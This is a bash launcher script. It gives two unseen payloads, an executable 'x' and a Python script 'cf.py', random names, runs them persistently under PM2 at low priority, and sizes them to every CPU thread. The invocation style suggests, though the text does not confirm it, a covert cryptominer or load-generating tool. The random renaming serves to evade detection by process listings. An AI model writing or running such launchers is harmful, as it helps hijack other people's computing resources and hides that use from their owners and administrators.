#!/bin/bash

random_name() {
    tr -dc A-Za-z0-9 </dev/urandom | head -c 20
}

MIN_TIME=650
MAX_TIME=900

# Random timer
TIMER=$(shuf -i "$MIN_TIME-$MAX_TIME" -n 1)

# Detect CPU threads
CPU_THREADS=$(nproc)

echo "[INFO] CPU Threads: $CPU_THREADS"
echo "[INFO] Waiting time: $TIMER seconds"

# Rename executable
NEW_V2=$(random_name)
mv x "$NEW_V2"
chmod +x "$NEW_V2"

# Create launcher
echo "./$NEW_V2 run --config=q.json" > bash.sh
NEW_SH="$(random_name).sh"
mv bash.sh "$NEW_SH"
chmod +x "$NEW_SH"

# Install PM2
npm install -g pm2

# Start launcher
pm2 start "./$NEW_SH"

# Rename Python script
NEW_PY="$(random_name).py"
mv cf.py "$NEW_PY"
chmod +x "$NEW_PY"

# Create Python launcher
echo "./$NEW_PY -t $CPU_THREADS" > bsh.sh
chmod +x bsh.sh
nice -n 19 ./bsh.sh
# Start Python launcher
nice -n 19 pm2 start ./bsh.sh --interpreter bash

# Wait
sleep "$TIMER"
